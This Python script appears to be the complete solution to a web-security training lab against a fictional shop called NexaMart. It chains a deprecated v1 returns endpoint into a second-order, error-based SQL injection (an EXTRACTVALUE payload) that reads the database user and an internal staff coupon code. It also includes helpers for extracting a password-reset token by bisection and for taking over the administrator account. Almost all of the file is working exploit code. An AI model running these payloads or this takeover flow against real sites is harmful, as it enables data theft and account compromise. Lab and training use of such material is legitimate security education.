#!/usr/bin/env python3
"""REST-INS-04: Returns through the retired v1 API. Complete solution script.

Reads the staff coupon through returns: the deprecated v1 document still describes opening a return, the
reason is stored safely, and the v2 status view concatenates it to count similar returns. The v2 view shows
the database's message, so EXTRACTVALUE() reads data through an error.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>'

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


def solve(shop, args):
    sign_in(shop, *LEARNER)
    key = api_key(shop)
    # 1. Another document: v1 is deprecated but still describes opening a return.
    _, _, v1, _ = call(shop, "GET", "/api/docs/openapi-v1.json")
    if "/orders/{number}/returns" not in (v1 or {}).get("paths", {}):
        raise Failed("the v1 document does not describe returns")
    # 2. One of your own orders.
    _, _, orders, _ = call(shop, "GET", "/api/v2/account/orders", key)
    number = orders["orders"][0]["order_number"]

    # 3. Open a return through v1 (stored safely), read it through v2 (concatenated).
    def open_and_read(reason):
        status, _, opened, _ = call(shop, "POST", f"/api/v1/orders/{number}/returns", key, {"reason": reason})
        if status != 201:
            raise Failed(f"the return was not opened ({status})")
        return call(shop, "GET", opened["lookup"], key)[2] or {}

    print(open_and_read("Arrived damaged"), file=sys.stderr)
    if "detail" not in open_and_read("Arrived damaged'"):
        raise Failed("the stored reason is not concatenated")

    # 4. Error-based: EXTRACTVALUE() puts a subquery's result into the error (about 30 characters).
    def leak(sql):
        detail = open_and_read(f"x' OR EXTRACTVALUE(1,CONCAT(0x7e,({sql})))-- -").get("detail", "")
        m = re.search(r"'~([^']*)'", detail)
        if not m:
            raise Failed(f"no value in the error: {detail!r}")
        return m.group(1)

    print("user:", leak("SELECT CURRENT_USER()"), file=sys.stderr)
    if leak("SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() "
            "AND table_name='coupons' AND column_name IN ('code','is_internal','is_active')") != "3":
        raise Failed("the coupons table does not look as expected")
    code = leak("SELECT code FROM coupons WHERE is_internal=1 AND is_active=1")
    return f"staff coupon {code}"


if __name__ == "__main__":
    main(solve)
